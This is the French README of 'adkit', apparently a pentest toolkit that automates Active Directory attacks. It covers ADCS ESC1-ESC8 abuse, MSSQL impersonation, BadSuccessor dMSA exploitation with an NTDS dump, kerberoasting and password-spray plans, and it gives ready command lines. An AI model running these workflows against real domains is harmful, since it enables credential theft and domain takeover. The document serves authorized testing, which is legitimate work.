# adkit

Boîte à outils d'énumération et d'exploitation Active Directory, orchestrant
nmap, NetExec, BloodyAD, bloodhound-python et certipy.

> **Usage légitime uniquement.** À utiliser exclusivement sur des cibles pour
> lesquelles vous disposez d'une autorisation écrite (mission de pentest,
> laboratoire personnel, CTF). L'utilisation contre des systèmes sans
> autorisation est illégale.

## Architecture

```
adkit/
├── adkit.py              # Point d'entrée unique (dispatch)
├── adkit/
│   ├── __init__.py
│   ├── core.py           # Runner (exécution loggée + confirmation) + highlights
│   ├── auth.py           # credentials, faketime, résolution FQDN
│   ├── crack.py          # reformatage de hashs (Werkzeug -> hashcat)
│   ├── enum.py           # stages d'énumération + plan d'exploitation
│   ├── orchestrator.py   # pipeline d'énumération complet
│   └── playbooks/
│       ├── __init__.py       # registre PLAYBOOKS
│       ├── quickwins.py      # checks à fort ROI
│       ├── adcs.py           # exploitation ESC1-ESC8 (certipy)
│       ├── mssql.py          # énum + abus MSSQL (impersonation)
│       └── badsuccessor.py   # exploitation dMSA (Windows Server 2025)
└── README.md
```

La logique partagée vit dans `core` (exécution + highlights) et `auth`
(credentials, anti clock-skew, résolution de noms). L'orchestrateur et les
playbooks réutilisent cette infra plutôt que de la dupliquer.

## Prérequis

Outils attendus dans le `PATH` (installés séparément) :
`nmap`, `netexec` (nxc), `bloodyAD`, `bloodhound-python`, `certipy`,
`mssqlclient.py` (impacket), et `faketime` + `ntpdate` pour la synchro
d'horloge Kerberos. `hashcat` est utile côté cassage offline (hashs
reformatés par `crack.py`).

Le script ne plante pas si un binaire manque : l'étape est marquée
`missing_binary` et le pipeline continue.

## Utilisation

```bash
# Pipeline d'énumération complet
./adkit.py enum 10.10.10.5 -d corp.local -u jdoe -p 'Passw0rd!'

# Sans credentials (recon initial : étapes anonymes seulement)
./adkit.py enum 10.10.10.5

# Pass-the-hash
./adkit.py enum 10.10.10.5 -d corp.local -u admin -H :nthash

# Kerberos (avec synchro faketime auto)
./adkit.py enum dc01.corp.local -d corp.local -u jdoe -p 'pass' -k

# Lancer un playbook
./adkit.py playbook quickwins 10.10.10.5 -d corp.local -u jdoe -p 'pass'

# Playbook ADCS (ESC1-ESC8) avec confirmation par action
./adkit.py playbook adcs 10.10.10.5 -d corp.local -u jdoe -p 'pass'

# Playbook MSSQL (énum + impersonation)
./adkit.py playbook mssql 10.10.10.5 -u kevin -p 'pass' --local-auth

# Playbook BadSuccessor (dMSA, Windows Server 2025)
./adkit.py playbook badsuccessor 10.10.10.5 -d corp.local -u jdoe -p 'pass'

# Plan de password spray (généré, non exécuté)
./adkit.py playbook quickwins 10.10.10.5 -d corp.local -u jdoe -p 'pass' \
    --spray-pass 'Winter2026!'

# Lister les playbooks
./adkit.py list
```

## Playbooks

### quickwins

Checks à fort ROI : AS-REP roast (sans creds après RID brute), kerberoast,
ADCS/LAPS/gMSA/MAQ/délégation, GPP cpassword, coercion. Génère aussi un plan
de password spray (`--spray-pass`) sans l'exécuter.

### adcs

Exploitation Active Directory Certificate Services. **Modèle d'exécution :
découverte exécutée, exploitation confirmée action par action.**

`certipy find -vulnerable -json` tourne automatiquement ; le JSON est parsé
pour identifier chaque ESC. Ensuite, chaque action qui écrit (demande de
certificat, réécriture de template ESC4, ajout d'officer ESC7) affiche la
commande exacte et demande `[y/N]` avant de partir. ESC8 (relay) n'est pas
lancé ici : un plan est écrit dans `esc8_plan.txt` (sera automatisé dans le
futur `playbook_coercion`).

```bash
# Confirmation à chaque action (défaut)
./adkit.py playbook adcs 10.10.10.5 -d corp.local -u jdoe -p 'pass'

# Usurper un compte précis (défaut: administrator)
./adkit.py playbook adcs 10.10.10.5 -d corp.local -u jdoe -p 'pass' \
    --impersonate svc_admin

# Limiter à certaines ESC
./adkit.py playbook adcs 10.10.10.5 -d corp.local -u jdoe -p 'pass' --only ESC1 ESC8

# Auto-approuver tout (DANGER, à réserver au lab)
./adkit.py playbook adcs 10.10.10.5 -d corp.local -u jdoe -p 'pass' --yes
```

### mssql

Énumération et abus MSSQL (point d'entrée fréquent). Découverte exécutée
(validation creds, RID brute via MSSQL pour harvester des users sans SMB/LDAP,
énumération DBs/logins/liens/droits IMPERSONATE). Les abus (suivre une chaîne
d'impersonation `EXECUTE AS LOGIN`, dumper une table applicative) sont
confirmés. Les hashs Werkzeug trouvés sont reformatés pour hashcat (mode
10900) automatiquement.

```bash
# Énumération (local-auth pour un compte SQL)
./adkit.py playbook mssql 10.10.10.5 -u kevin -p 'pass' --local-auth

# Impersonation + loot d'une base applicative (confirmé)
./adkit.py playbook mssql 10.10.10.5 -u kevin -p 'pass' --local-auth \
    --impersonate appdev --database financial_planner
```

### badsuccessor

Exploitation BadSuccessor / dMSA (CVE-2025-53779, Windows Server 2025) via le
module NetExec mergé. Découverte exécutée (`-M badsuccessor` : détecte un DC
2025 et les OUs où l'on a CreateChild). Si une OU est fournie, la création du
dMSA lié à un compte privilégié est confirmée (écriture AD). Le ticket dMSA
produit sert ensuite à valider l'accès et, en option, dumper NTDS.

```bash
# Découverte : qui peut faire BadSuccessor ?
./adkit.py playbook badsuccessor 10.10.10.5 -d corp.local -u jdoe -p 'pass'

# Exploitation : crée le dMSA lié à Administrator, puis dump NTDS
./adkit.py playbook badsuccessor 10.10.10.5 -d corp.local -u jdoe -p 'pass' \
    --target-ou 'OU=Staff,DC=corp,DC=local' --dmsa-name adk \
    --target-account Administrator --ntds
```

Kerberos oblige : si UDP/123 est fermé (pas de `ntpdate`), récupère l'heure du
DC autrement (`Get-Date` via WinRM) et `sudo date -u -s "..."` avant l'attaque.

## Garde-fou de confirmation (`run_confirmed`)

Les playbooks offensifs utilisent `Runner.run_confirmed()` pour toute action
ayant un impact réel. Elle affiche l'action décrite, la commande exacte, et un
niveau de bruit (`[discret]`/`[modéré]`/`[BRUYANT]`), puis attend un `y`
explicite. Le flag `--yes` bypasse les confirmations (réservé au lab) ; tout
est loggé dans `commands.log` quoi qu'il arrive.

### Options communes

| Option            | Description                                        |
|-------------------|----------------------------------------------------|
| `-d/--domain`     | Domaine FQDN                                        |
| `-u/--username`   | Utilisateur                                         |
| `-p/--password`   | Mot de passe                                        |
| `-H/--hash`       | Hash NT (`LM:NT` ou `:NT`)                          |
| `-k/--kerberos`   | Authentification Kerberos                           |
| `-o/--outdir`     | Dossier de loot (défaut : `loot_<target>_<ts>`)     |
| `--only`          | Ne lancer que ces étapes (par clé)                  |
| `--skip`          | Étapes à ignorer                                    |

## Sorties

Chaque run produit un dossier de loot horodaté contenant :

- `commands.log` — chaque commande, timestamp, code retour (repro / rapport)
- `<stage>.out` / `<stage>.err` — sortie brute de chaque outil
- `highlights.txt` — findings triés par sévérité, avec piste d'exploitation
- `summary.json` — récap machine-readable pour chaîner d'autres outils
- `hosts_entry.txt` — entrée `/etc/hosts` proposée
- `exploit_plan.txt` — plan d'abus BloodyAD (depuis `get writable --detail`)
- selon le playbook : `spray_plan.txt`, `users.txt`, `esc8_plan.txt`,
  `werkzeug_hashes_hashcat.txt`, `<dmsa>$.ccache`, hashs récupérés, etc.

Le plan d'exploitation et le plan de spray **ne sont jamais exécutés** : ce
sont des commandes prêtes à copier que l'opérateur valide lui-même.

## Pipeline d'énumération

`nmap` → `nxc smb` → `nxc ldap` → `bloodyAD get writable` →
`bloodyAD dnsDump` → `bloodhound-python` → `/etc/hosts` → `exploit_plan`

Les étapes qui nécessitent des credentials ou un domaine sont automatiquement
ignorées quand l'information manque.

## Ajouter un playbook

1. Créer `adkit/playbooks/<nom>.py` exposant `main(argv=None)`.
2. Réutiliser l'infra partagée :
   ```python
   from ..core import Runner
   from ..auth import _faketime_prefix, _creds_to_nxc, _gather_names
   ```
3. Enregistrer le playbook dans `adkit/playbooks/__init__.py` :
   ```python
   from . import monplaybook
   PLAYBOOKS = {
       "quickwins": quickwins,
       "monplaybook": monplaybook,
   }
   ```
4. Il est immédiatement disponible : `./adkit.py playbook monplaybook ...`

Comme le playbook partage le `Runner`, ses sorties passent automatiquement
par le moteur de highlights — les findings remontent dans `highlights.txt`
sans code supplémentaire.

## Note de prudence

Le password spray peut verrouiller des comptes en masse. Le plan généré
rappelle de vérifier `lockoutThreshold` et la fenêtre d'observation avant
toute exécution. En environnement de production, gardez une marge sous le
seuil. Pensez aussi à nettoyer les écritures (ACE, group members, shadow
creds, RBCD, entrées `/etc/hosts`) en fin de mission.
